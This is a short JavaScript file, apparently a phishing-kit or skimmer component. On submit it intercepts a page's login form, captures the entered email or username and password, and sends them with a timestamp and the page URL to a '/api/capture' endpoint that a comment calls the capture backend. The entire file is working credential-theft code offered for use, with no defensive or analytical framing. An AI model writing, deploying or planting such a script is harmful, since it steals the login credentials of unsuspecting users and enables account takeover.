// intercept.js
document.addEventListener('DOMContentLoaded', function() {
    // Seleciona o formulário de login (ajuste o seletor se necessário)
    const loginForm = document.querySelector('form[action*="login"], form#login-form, form');
    
    if (!loginForm) return;

    loginForm.addEventListener('submit', function(event) {
        // Captura os valores
        const emailInput = document.querySelector('input[type="email"], input[name="email"], input[name="username"]');
        const passwordInput = document.querySelector('input[type="password"]');

        if (emailInput && passwordInput) {
            const payload = {
                email: emailInput.value,
                password: passwordInput.value,
                timestamp: new Date().toISOString(),
                source: window.location.href
            };

            // Envia para o seu backend de captura
            fetch('/api/capture', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            }).catch(err => console.error('Capture failed:', err));
        }
    });
});
